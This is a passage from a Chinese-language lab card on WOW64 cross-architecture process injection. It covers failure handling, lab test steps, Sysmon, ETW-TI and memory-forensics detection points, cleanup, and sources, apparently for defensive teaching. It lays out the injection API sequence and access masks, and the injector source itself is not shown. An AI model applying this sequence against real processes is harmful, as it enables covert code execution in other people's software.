| 目标路径/注册表视角未换算 | 本卡只做内存写与上下文演示，不让目标按字符串路径 `LoadLibrary`、不写目标注册表，因此本卡主链不受重定向影响；若教学扩展改为让 WOW64 目标自己打开 `System32\foo.dll` 或读 `HKLM\Software\CSKF\Lab`，目标实际访问的是 `SysWOW64\foo.dll` 与 `HKLM\Software\WOW6432Node\CSKF\Lab`（未换算会拿到错误位数 DLL 导致 193 错误，或读到 64 位视图不存在的键值）。`Wow64DisableWow64FsRedirection` 在 x64 注入器内调用无效，不能改变目标视角 | 扩展场景由调用方定 | 自检日志 `selftest.fs_redir_probe` 记录 x64 下返回失败 |
| TID 不属于 `<TARGET_PID>`、TID 已退出或等于当前线程 TID | `verifyThreadOwnership` 在 `OpenThread` 前抛 `E_VERIFY`（参数 0/自身 TID 在入口抛 `E_ARG`）；若已挂起后发生后续失败，`SuspendGuard` 只执行一次 `ResumeThread` 退回本程序加的挂起计数，不强行放行原本被他人挂起的线程 | 1 或 3 | `E_ARG` / `E_VERIFY`（`fatal`；挂起未恢复成功时另有 `rollback.forced` WARN） |
| `OpenProcess`/`OpenThread`/写内存/建线程返回 `ERROR_ACCESS_DENIED`（如 PPL、高完整性目标、缺少 `SeDebugPrivilege`、EDR 句柄过滤）或 `NtCreateThreadEx` 返回 `0xC0000022` | 不尝试绕过保护；若失败发生在 `prepareRemoteRxBuffer` 内部或建线程调用阶段，未创建线程的远程页已用 `VirtualFreeEx` 释放（建线程失败分支由调用方 catch 释放） | 4 | `E_PERM`（`fatal`） |
| 目标启用 ACG（`ProcessDynamicCodePolicy`）或强制签名策略导致 `VirtualProtectEx` 改 RX 失败 | 内存准备函数在 `VirtualFreeEx` 释放 RW 块后抛异常，不创建远程线程；不在目标上留私有可执行页 | 4（权限拒绝）或 3（策略返回其它校验错误） | `E_PERM` 或 `E_VERIFY`（`fatal`） |
| 显式配置不存在、JSON 语法/BOM/编码/重复键错误、字段类型不符、`log_level` 非枚举、缺 `--lab-owned`、未显式给 PID/TID | 在打开目标进程之前失败退出，不产生任何跨进程行为 | 1 或 3（读取被拒为 4） | `E_ARG` / `E_JSON` / `E_VERIFY` / `E_PERM`（`fatal`） |

靶场建议验证顺序（在隔离虚拟机快照后执行）：先用 x86（32 位）工具集编译一个每秒打印一次递增心跳的简单循环 EXE（例如 `cl /nologo hello_loop.cpp` 在 VS 2022 **x86** Native Tools Command Prompt 中执行，生成 32 位 EXE；编译后用 PowerShell 或工具确认 PE `Machine=0x14C`）并启动；另取 5 字节测试桩写入 `./payload/shellcode_x86.bin`；先跑 `WOW64跨架构注入.exe --selftest`，再跑 `--inspect-only --target-pid <PID> --target-tid <TID>` 确认 `image_base32` 与 `Eip/Esp` 均小于 4GB，最后加 `--lab-owned` 跑完整模式并确认靶进程心跳继续、注入器退出 0。若换用原生 x64 测试进程做对照，只建议跑 `--inspect-only` 观察 `ERROR_INVALID_PARAMETER`（87）分支，不对其跑完整模式。

## 对应检测观测

以下观测点依据库内 [进程注入家族：检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)（「CreateRemoteThread（Vanilla）」「Early Bird / 线程劫持」行、Sigma `GrantedAccess` 方向与第 5 节盲区第 1、7 条）、[进程注入家族：机制与源码拆解](../../../检测响应/内存与执行环境/进程注入家族/机制与源码拆解.md)、[Windows 审计与 Sysmon：检测映射](../../../检测响应/检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../检测响应/Sysmon日志采集/README.md) 与 [内存取证与执行痕迹 README](../../../检测响应/内存与执行环境/内存取证与痕迹/README.md) 整理。本卡只做文档核对，**未在实机采集事件**；Sysmon 字段以目标安装版本 manifest 为准，ETW-TI 事件编号随 Windows 构建版本变化（建议按事件名/provider 匹配），具体 SIEM 规则名、规则 ID 与告警阈值**写卡时回填**。

- **Sysmon 10（`ProcessAccess`）——跨架构来源与权限掩码组合**：完整模式 `OpenProcess` 的 `GrantedAccess` 为 `0x143A`，只读检查模式为 `0x1410`。重点字段：`SourceImage`（本卡 x64 注入器路径）、`SourceProcessId`、`SourceProcessGUID`、`TargetImage`（32 位目标路径）、`TargetProcessId`、`TargetProcessGUID`、`GrantedAccess`、`CallTrace`（配置调用栈采集时）与 `Hashes`。`0x143A` 同时包含 `0x2`（`PROCESS_CREATE_THREAD`）、`0x8`（`VM_OPERATION`）与 `0x20`（`VM_WRITE`，合起来即 `0x2A`/`0x28` 组合），对应检测映射中 `GrantedAccess` 含 `0x28`（`VM_WRITE|VM_OPERATION`）+ `0x2`（`CREATE_THREAD`）的方向。**跨架构特征**：`SourceImage` 是 64 位映像（不在 `SysWOW64` 下、PE `Machine=0x8664`），而 `TargetImage` 是 32 位 WOW64 进程；但要注意合法软件（调试器、性能分析器、32 位辅助工具的 x64 服务）也可能跨架构打开进程。Sysmon 10 受 XML `<ProcessAccess>` 过滤与社区规则排除项影响，且 **`OpenThread` 打开线程句柄本身不产生 Sysmon 10**——若复用已有进程句柄或只调上下文 API，`0x143A` 事件可能不存在或只剩一条更早的低权限 `0x1410` 记录。

- **Sysmon 8（`CreateRemoteThread`）——跨架构线程创建与 32 位起始地址**：`CreateRemoteThread` 和 `NtCreateThreadEx` 都会进入内核线程创建通知回调，通常均产生 Sysmon 8（若仅把本卡 `--use-ntcreate` 换成内核直接回调覆盖更全的采集器，事件字段一致）。关键字段：`SourceImage`、`SourceProcessId`、`TargetImage`、`TargetProcessId`、`NewThreadId`、`StartAddress`、`StartModule`、`StartFunction`。本卡特征：
  - `StartAddress` 是一个**小于 `0x100000000`（4GB）的 32 位范围值**（在 64 位十六进制文本中显示为类似 `0x1f40000` 的短地址，而非 `0x00007ff...` 高半区地址），且指向目标内 `MEM_PRIVATE` 页。
  - 因为起点不是任何已加载模块的导出函数，`StartModule` 与 `StartFunction` **为空**；这与 DLL 注入时 `StartFunction` 为 `kernel32!LoadLibraryA/W` 的典型形态明显不同。但如果其它实现把起点设为模块内 trampoline 再跳入私有页，`StartModule` 可能非空，因此不能只靠 `StartModule` 为空做唯一判据。
  - 防守规则常见漏配点：按 64 位惯例假设远程代码地址必在高半区、或只匹配 `StartAddress` 落在特定模块外却排除了 `0xFFFFFFFF` 以下的低地址。对 WOW64 目标应明确纳入 `<4GB` 且无模块归属的 `StartAddress`。
  - 本卡测试桩在毫秒级退出，新线程早已不存在，但 Sysmon 8 与 EDR 进程/线程事件已经产生——「事后看目标没有新常驻线程」不能排除注入。

- **Sysmon 1（`ProcessCreate`）与 Sysmon 7（`ImageLoad`）——`SysWOW64` 路径的 32 位模块与进程架构指纹**：
  - Sysmon 1：记录注入器启动（`Image` 为注入器路径、`CommandLine` 含 `--target-pid`、`--target-tid`、`--shellcode-x86-file` 或 `--lab-owned` 等可见参数——这也是用命令行传 PID 的暴露面；`Hashes`、`ParentImage`）以及观测窗口内新建的靶进程（若靶进程事先已启动则无新 Sysmon 1）。对 WOW64 目标进程本身，Sysmon 1 的 `Image` 是该 32 位 EXE 的真实磁盘路径（不一定是 `SysWOW64` 目录，例如自编译在 `C:\lab\` 下的 32 位 EXE 也在 `C:\lab\`），要判定其为 WOW64 应结合 PE 头 `Machine=0x014C` 或随后的 `SysWOW64\ntdll.dll` 加载。若讨论 32 位进程经 `%SystemRoot%\Sysnative\` 启动 64 位 helper 的场景，Sysmon 1 中子进程 `Image` 解析为真实 `System32` 路径，父进程 `CommandLine` 可能保留 `Sysnative` 字样——`Sysnative` 是 32 位程序访问原生系统工具的常见正常写法，**单独出现不构成恶意指标**。
  - Sysmon 7：WOW64 目标运行时的系统 32 位模块来自 **`C:\Windows\SysWOW64\`**（典型如 `C:\Windows\SysWOW64\ntdll.dll`、`C:\Windows\SysWOW64\kernel32.dll`、`C:\Windows\SysWOW64\kernelbase.dll`），字段 `Image`（宿主进程路径）、`ImageLoaded`（被加载模块路径）、`Signed`/`SignatureStatus` 可直接看到该路径差异。同时 WOW64 进程地址空间里还会加载 64 位的 WOW64 转换层组件（如 `System32` 下的 `ntdll.dll`（64 位副本）与 `wow64.dll`/`wow64win.dll`/`wow64cpu.dll`）——**在 WOW64 进程里看到 `SysWOW64` 32 位模块与少量 64 位转换层模块并存是正常的结构特征，不是入侵证据**。本卡把 shellcode 写入 `MEM_PRIVATE` 私有页执行，**不会为该页产生 Sysmon 7**；只有在后续步骤让目标加载了额外 32 位 DLL 或自备测试模块时，才会新增指向 `SysWOW64`（或自备目录）的 Sysmon 7。自定义采集器用 `EnumProcessModules` 时若不带 32 位视图标志（Toolhelp 需 `TH32CS_SNAPMODULE32`）会漏看 `SysWOW64` 模块，造成「目标没加载 32 位 ntdll」的假象。

- **WOW64 转换层 ETW、内核态 ETW 与 ETW-TI**：
  - **关于「WOW64 转换层 ETW」的边界说明**：WOW64 转换层（用户态 `wow64.dll`/`wow64win.dll`/`wow64cpu.dll` 与内核侧系统调用转换路径）负责 32 位 `SysWOW64\ntdll.dll` 系统调用向 64 位内核的过渡，涉及从 32 位栈/寄存器约定切到 64 位调用再切回（如 `wow64cpu` 中的转换入口）。库内**未归档一个公开文档化、事件清单固定的独立「WOW64 转换层」ETW provider GUID**，本卡不编造其 GUID；若使用内核态性能/系统调用 ETW（NT Kernel Logger / SystemTrace 的 syscall 或采样栈事件）或安全产品的跨架构栈回溯，转换层活动的典型痕迹是**调用栈或采样指令指针横跨 64 位 `wow64cpu`/`ntdll` 转换帧与 32 位 `SysWOW64` 模块帧的混合栈**，以及 32 位线程的 syscall 指令路径与普通 x64 `syscall` 路径不同。库内专用 provider 名称/GUID 与事件 ID **写卡时回填**。
  - **ETW-TI（`Microsoft-Windows-Threat-Intelligence`，GUID `F4E1897C-BB5D-5668-F1D8-040F4D8DD344`）与 EDR 内核回调**：可观测本卡完整链路的底层本机调用序列：`NtOpenProcess`（`0x143A`/`0x1410`）→ `NtQueryInformationProcess`（信息类 `26`）与 `NtReadVirtualMemory`（读 `peb32+0x08` 的 4 字节）→ `NtOpenThread`（掩码 `0x001A`）/`NtSuspendThread`/`NtGetContextThread`/`NtSetContextThread`（上下文原值回写也有一次 `SetContext` 调用，但因为 `Eip` 新旧值相同，只比对 `NewEip != OldEip` 的规则不会命中）/`NtResumeThread` → `NtAllocateVirtualMemory`（`MEM_COMMIT|MEM_RESERVE`、RW）→ `NtWriteVirtualMemory` → `NtProtectVirtualMemory`（`NewProtect=PAGE_EXECUTE_READ 0x20`）→ `NtCreateThreadEx`（跨进程，`StartRoutine` `<4GB`）。关键关联字段：源/目标 PID 与映像、目标 TID、`DesiredAccess`/`GrantedAccess`、分配地址与大小、旧/新页保护、`BaseAddress` 是否落在 32 位地址区间、以及内核栈回溯 `CallStack`。ETW-TI 是受保护 provider，普通用户态 `logman` 会话收不到这些事件，需要 AM-PPL 安全产品或具备相应内核权限的消费者（见检测映射第 1、5.1 条盲区）。
  - **其他内核 ETW 与 Windows 安全/应用日志**：`Microsoft-Windows-Kernel-Process` 的线程创建事件（含 `ThreadCreate` 的起始地址字段，部分版本事件头或载荷带 WOW64 标识，字段名以目标 build manifest 为准）；若开启对象访问审核与进程/线程 SACL，安全日志 `4656`/`4658`/`4663` 可看到进程句柄请求掩码 `0x143A`/`0x1410` 或线程掩码 `0x001A`（默认未配置 SACL 时不产生）；`4688`（启用命令行审计时）对应 Sysmon 1；若远端 shellcode 崩溃导致目标进程异常终止，Application 日志会出现应用程序错误 **1000**（异常代码常为 `0xc0000005` 或 `0xc000001d`）与 Windows Error Reporting **1001**。

- **32 位私有可执行页与 WOW64 `Eip` 视角（内存取证与扫描）**：在目标进程 `<4GB` 地址范围内用 `VirtualQueryEx` 连续枚举（或在事后用内存转储扫描），可找到一块 `Type == MEM_PRIVATE`、`State == MEM_COMMIT`、`Protect == PAGE_EXECUTE_READ`（`0x20`）、大小为页对齐后的载荷长度（例如一页 4 KB）、且 `GetMappedFileNameW` 返回 0（无映射文件路径）的区域；页首字节与 `<SHELLCODE_X86_FILE>` 一致（对推荐测试桩即 `31 C0 C2 04 00`，后面是 `VirtualAllocEx` 初始化的零填充）。若配合线程上下文快照，新远程线程的当前执行位置体现在 **32 位 `Eip`**（而非 64 位 `Rip`）落在该私有页区间，且初始 `Esp` 指向低 4GB 的 32 位线程栈。库内 [进程注入家族：检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md) 第 5.7 条明确指出 WOW64 上下文采集盲点：只解析原生 64 位 `Rip` 的采集器或检测规则会漏掉 WOW64 `Eip` 落入非模块区的情况，因此检测逻辑必须同时检查 32 位上下文接口返回的 `Eip`（`Wow64GetThreadContext` 视角）或内核记录的 32 位线程指令指针。内存工具方面可用 pe-sieve 类扫描或 Volatility 3 `malfind`（针对 WOW64 进程正确解析 32 位 VAD/页表视图）发现此类私有可执行页。误报主要来自 32 位 JIT 运行时（32 位浏览器 JS JIT、x86 .NET/Java 动态代码缓存）的 `MEM_PRIVATE` RX/RWX 页，应结合「**外部 x64 源进程写入 → 随后跨进程建线程且起点落在该私有页**」的时间序列与写入者身份收敛，而不是看到私有可执行页就告警。Sysmon 25（`ProcessTampering`）主要覆盖映像替换/文件锁定类篡改，单纯 `VirtualAllocEx`+`WriteProcessMemory`+`CreateRemoteThread` **通常不产生 Sysmon 25**，不应作为主要依赖项。

- **ATT&CK 编号与库内检测映射链接**：本卡主编号回填 **`T1055`（Process Injection，<https://attack.mitre.org/techniques/T1055/>）**——按清单约定，WOW64 跨架构注入这一「跨位数视角与转换条件」本身在 ATT&CK 中**无独立子技术**，不强行编造跨架构专属子编号。载体细分上：本卡远程线程直接跑裸字节 shellcode 接近无独立子编号的通用注入/远程线程执行形态（若载体改为写整个 PE 映像可归 `T1055.002`，改为只劫持既有线程 `Eip` 则对应 `T1055.003`，对应子技术页面与测试不在本卡展开）。库内映射与对照资料：[进程注入家族：检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)、[T1055 进程注入子技术对照与关键命令注释](../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[Atomic Red Team T1055 基类目录](../../../检测响应/内存驻留与进程执行/AtomicRedTeam/atomics/T1055/T1055.md)（库内索引文件，库内未归档专门的 WOW64 跨架构 Atomic 测试条目）、[Windows 审计与 Sysmon：检测映射](../../../检测响应/检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sigma 规则 README](../../../检测响应/Sigma规则/README.md)。针对「x64 源进程 + `GrantedAccess` 含 `0x28/0x2A` + 对 WOW64 目标建起点低于 4GB 的无模块远程线程」组合的专属规则名与阈值**写卡时回填**。

## 清理与回滚

- **程序内自动回滚（失败路径）**：线程挂起由 `SuspendGuard` 保证只退回本程序 `SuspendThread` 加上的那一次计数（原挂起计数 `prev` 不为 0 时不会误放行他人挂起的线程）；若 `ResumeThread` 两次尝试均失败会记录 `rollback.forced` WARN，此时**不要继续使用该靶进程**，直接终止靶进程或恢复快照。远程内存在「尚未创建远程线程」的任何失败点都会通过 `VirtualFreeEx(..., MEM_RELEASE)` 释放（`prepareRemoteRxBuffer` 内部失败自释放，建线程抛异常由调用方 catch 释放）；一旦 `createWow64RemoteThread` 成功返回，程序绝不再释放远程页，避免线程取指中访问已释放内存。
- **正常完成后的远程页回收**：远程 RX 私有页在程序退出 0 后仍留在目标 WOW64 进程中（只是 `hThread`/`hProc` 句柄已关闭）。彻底清理的唯一简单可靠办法是结束本次自建的测试进程：在测试虚拟机 PowerShell 中确认 PID 归属后执行 `Stop-Process -Id <TARGET_PID> -Force`（**只对自建测试 PID 使用，禁止按名称批量结束系统进程**），再用 `Get-Process -Id <TARGET_PID> -ErrorAction SilentlyContinue` 验证无输出。若实验前对测试虚拟机打了快照，直接恢复快照可同时清除远程页残留、异常崩溃产生的 WER 报告与转储文件。
- **无系统文件与注册表写入需恢复**：本卡**不写** `System32`/`SysWOW64` 任何文件、不写注册表（`System32→SysWOW64` 与 `HKLM\Software→WOW6432Node` 仅为内存字符串换算演示）、不创建服务或计划任务、不改网络与证书配置，因此无需还原系统目录或导出注册表备份。`probeFsRedirectionInSelf` 在 x64 进程内预期返回 `FALSE`（零状态改变）；若意外返回成功，函数内部已立即调用 `Wow64RevertWow64FsRedirection(oldVal)` 恢复原值。
- **删除本地编译与运行产物**：在临时编译/运行目录删除 `WOW64跨架构注入.exe`、`WOW64跨架构注入.obj`、临时 `cskf.json`、重定向生成的 `verify.jsonl` 以及测试用 `payload\shellcode_x86.bin`（PowerShell：`Remove-Item .\WOW64跨架构注入.exe, .\WOW64跨架构注入.obj, .\cskf.json, .\verify.jsonl, .\payload\shellcode_x86.bin -Force -ErrorAction SilentlyContinue`）。仓库中只保留本卡 Markdown，不提交 `.exe`、`.obj`、`.bin`、日志或含本机 PID 的临时配置；可用 `git status --short` 核对工作区只出现预期文件变更。
- **恢复环境变量与采集配置**：清除测试会话临时设置的 `CSKF_*` 变量——PowerShell `Remove-Item Env:CSKF_CONFIG, Env:CSKF_TARGET_PID, Env:CSKF_TARGET_TID, Env:CSKF_SHELLCODE_X86_FILE, Env:CSKF_LOG_LEVEL -ErrorAction SilentlyContinue`，Bash `unset CSKF_CONFIG CSKF_TARGET_PID CSKF_TARGET_TID CSKF_SHELLCODE_X86_FILE CSKF_LOG_LEVEL`；复验 `Get-ChildItem Env:CSKF_*`（Bash `env | grep '^CSKF_'`）为空。若临时改过 Sysmon XML 配置（例如放宽 Event 8/10 过滤），用实验前备份恢复（如 `sysmon64 -c backup-sysmon.xml`）并核对 `sysmon64 -c` 配置哈希；若自建了 ETW 会话，用 `logman stop <会话名> -ets` 停止并删除导出的 `.etl` 副本；若为句柄审计临时加过进程 SACL，靶进程退出后句柄对象即销毁，并复验 `auditpol /get /category:*` 已恢复原状。
- **复验方法**：确认自建靶进程已退出（或快照已恢复）；若在不结束靶进程的情况下单独核对失败回滚，可用 `VirtualQueryEx` 确认没有残留本次新分配的可执行 `MEM_PRIVATE` 页、目标线程 `Eip` 与进入前一致且未处于额外挂起态；确认本地二进制、日志与临时 JSON 已删除、`CSKF_*` 环境变量已清空；把实验记录的证据状态如实标注（本卡交付时为 `文档核对`，未实机执行）。

## 来源与许可

### 库内文件

- [数据契约](../../../../项目文档/数据契约.md)（代码卡 7 字段卡头、分段与注释、收尾四节与写入边界）、[写作规范](../../../../项目文档/写作规范.md)（直接写法与详尽注释要求）、[代码卡组装公共约定](../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符命名与四层注入、JSON Lines 字段与脱敏、退出码 0–4 与 `E_*` 短码、第 7.1 节分段上限与注释下限、第 8 节 MSVC/Windows SDK 版本基线）、[RED-C2X-HANDOFF.md](../../../../RED-C2X-HANDOFF.md)（R-C2X-163 需求行：WOW64 跨架构调用链、占位符、失败分支与检测观测；本次按任务边界只写本卡文件，未改清单与目录 README）。
- [线程执行劫持（R-C2X-148）](线程执行劫持.md)（同目录相近卡：`<TARGET_TID>` 卡级声明约定、`GrantedAccess`/`OpenThread` 权限掩码、TID 归属 PID 核验、WOW64 上下文注意事项与 `Sysmon 10` 边界写法参照）、[跨进程注入权限准备（R-C2X-159）](跨进程注入权限准备.md)（`IsWow64Process2` 的 `processMachine`/`nativeMachine` 语义、`PROCESS_QUERY_LIMITED_INFORMATION` 与预检分类参照）、[HTML 接触点（R-C2X-87）](caldera/HTML接触点.md)（新版代码卡分段与收尾排版参照）。
- [进程注入家族：机制与源码拆解](../../../检测响应/内存与执行环境/进程注入家族/机制与源码拆解.md) 与 [进程注入家族：检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)（WOW64 `PEB`/`WOW64_CONTEXT` 视角、Sysmon 8/10 映射、Sigma `GrantedAccess` 组合、ETW-TI 权限门槛与第 5.7 条 WOW64 上下文采集盲点）；来源与许可说明见 [进程注入家族来源说明](../../../参考资料/来源说明/红队与对抗/进程注入家族.md)。其中库内 `transacted_hollowing`（GPL-3.0 上游参考）的 `hollowing_parts.cpp` 与库内 mimikatz `kull_m_process.c`（`ProcessWow64Information` 缓冲区取指针宽度处）仅作调用方式与偏移事实核对，**本卡未复制其源码或 GPL 代码片段**。
- [T1055 进程注入子技术对照与关键命令注释](../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md) 与 [Atomic Red Team T1055.md](../../../检测响应/内存驻留与进程执行/AtomicRedTeam/atomics/T1055/T1055.md)（T1055 技术/子技术对照；固定提交与许可见对应目录来源说明）、[Windows 审计与 Sysmon：检测映射](../../../检测响应/检测工程与证据/Windows审计与Sysmon/检测映射.md) 及其[来源说明](../../../参考资料/来源说明/红队与对抗/Windows审计与Sysmon.md)（Sysmon 事件字段与配置边界）、[Sysmon 日志采集 README](../../../检测响应/Sysmon日志采集/README.md)、[Sigma 规则 README](../../../检测响应/Sigma规则/README.md)、[内存取证与执行痕迹 README](../../../检测响应/内存与执行环境/内存取证与痕迹/README.md)（Volatility `malfind` 与非映像可执行页方向）。

### 官方文档与标准（静态契约核对，取得/核对日期见注）

以下 Microsoft Learn 条目按 Windows 10/11（SDK 10.0.22621）接口契约静态核对；除已在库内归档核对 `ms.date` 与提交号的页面外，其余在线页的 `ms.date` **未在本次离线整理中重新联网抓取**，实机编译运行前以本机安装的 SDK 10.0.22621 头文件与微软在线文档为准。文档许可为 CC BY 4.0（代码示例许可以各页声明为准）。

| 标题 | 发布者 | 原始地址 | 版本 / 核对状态 | 许可 |
| --- | --- | --- | --- | --- |
| IsWow64Process2 function (processthreadsapi.h) | Microsoft Learn | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-iswow64process2> | Windows 10 1703+；`processMachine` 对原生 x64 为 `IMAGE_FILE_MACHINE_UNKNOWN`、WOW64 x86 为 `IMAGE_FILE_MACHINE_I386`；需 `PROCESS_QUERY_LIMITED_INFORMATION`；在线 `ms.date` 未离线重抓 | 文档 CC BY 4.0 |
| Wow64GetThreadContext / Wow64SetThreadContext (wow64apiset.h) | Microsoft Learn | <https://learn.microsoft.com/en-us/windows/win32/api/wow64apiset/nf-wow64apiset-wow64getthreadcontext> ；<https://learn.microsoft.com/en-us/windows/win32/api/wow64apiset/nf-wow64apiset-wow64setthreadcontext> | `WOW64_CONTEXT` 与 `WOW64_CONTEXT_CONTROL`（`winnt.h`）；非 WOW64 目标返回 `ERROR_INVALID_PARAMETER`（87）；在线 `ms.date` 未离线重抓 | 文档 CC BY 4.0 |
| Wow64DisableWow64FsRedirection / Wow64RevertWow64FsRedirection (wow64apiset.h) | Microsoft Learn | <https://learn.microsoft.com/en-us/windows/win32/api/wow64apiset/nf-wow64apiset-wow64disablewow64fsredirection> ；<https://learn.microsoft.com/en-us/windows/win32/api/wow64apiset/nf-wow64apiset-wow64revertwow64fsredirection> | 仅 WOW64 进程内有效、按调用线程（per-thread）作用于文件系统重定向、不影响注册表重定向；在线 `ms.date` 未离线重抓 | 文档 CC BY 4.0 |
| File System Redirector / Registry Redirector | Microsoft Learn | <https://learn.microsoft.com/en-us/windows/win32/winprog64/file-system-redirector> ；<https://learn.microsoft.com/en-us/windows/win32/winprog64/registry-redirector> | `System32`↔`SysWOW64` 重定向、`Sysnative` 虚拟别名（仅 WOW64 内有效）、`HKLM\Software` 到 `WOW6432Node` 重定向与共享/反射键例外；在线 `ms.date` 未离线重抓 | 文档 CC BY 4.0 |
| NtQueryInformationProcess (ntdll) / CreateRemoteThread / NtCreateThreadEx | Microsoft Learn | <https://learn.microsoft.com/en-us/windows/win32/api/winternl/nf-winternl-ntqueryinformationprocess> ；<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createremotethread> ；<https://learn.microsoft.com/en-us/windows/win32/api/winternl/nf-winternl-ntcreatethreadex> | `ProcessWow64Information=26` 数值按清单与库内上游用法核对；`NtCreateThreadEx` 原型以 SDK `winternl.h`/头文件契约为准；在线 `ms.date` 未离线重抓 | 文档 CC BY 4.0（以页面声明为准） |
| VirtualAllocEx / WriteProcessMemory / VirtualProtectEx / OpenThread | Microsoft Learn | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualallocex> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-writeprocessmemory> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotectex> ；<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-openthread> | 远程内存权限 `PROCESS_VM_OPERATION`/`PROCESS_VM_WRITE`/`PROCESS_VM_READ` 与线程权限 `THREAD_GET_CONTEXT` 等按 SDK 10.0.22621 常量核对；在线 `ms.date` 未离线重抓 | 文档 CC BY 4.0 |
| Windows SDK 与 MSVC 工具集（D02 第 8 节基线） | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://visualstudio.microsoft.com/vs/> | Windows SDK 10.0.22621；MSVC 19.3x（VS 2022 17.x x64 工具集），实际版本以本机 `cl` 输出为准 | 官方工具与文档许可按对应发行页 |
| MITRE ATT&CK：T1055 Process Injection | The MITRE Corporation | <https://attack.mitre.org/techniques/T1055/> | 页面版本以官方站点为准（离线未重抓版本号）；跨架构 WOW64 注入无独立子技术 | CC BY-SA 4.0（编号与名称仅作出处标注） |

### 许可

本文与所附 `WOW64跨架构注入.cpp` C++17 源码为项目原创内容，采用 **MIT** 许可（项目补写）。源码未复制上游 `transacted_hollowing` 或 mimikatz 代码，独立实现了清单给定的公开/半公开 Win32 与 `ntdll` 接口调用链，并补写了防御教学所需的护栏、上下文原值回写、低 4GB 校验、重定向换算与回滚逻辑。文中引用的 Microsoft 产品名、API 名、事件编号、ETW Provider GUID、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对。文中不包含真实 C2 地址、公网 IP、令牌、凭据、密钥、真实主机名或可执行恶意样本，JSONL 示例中的时间戳、PID、TID 与地址均为虚构示意值，推荐的 5 字节测试桩（`31 C0 C2 04 00`）只做寄存器清零与线程返回。阅读与导入本卡不会执行任何注入行为；在隔离靶场编译运行须由操作者确认授权并负责快照回滚。

取得日期：库内来源取得日期按各来源说明（2026-12-20 至 2026-12-22）记录，本卡静态整理与文档核对日期为 2026-12-23。

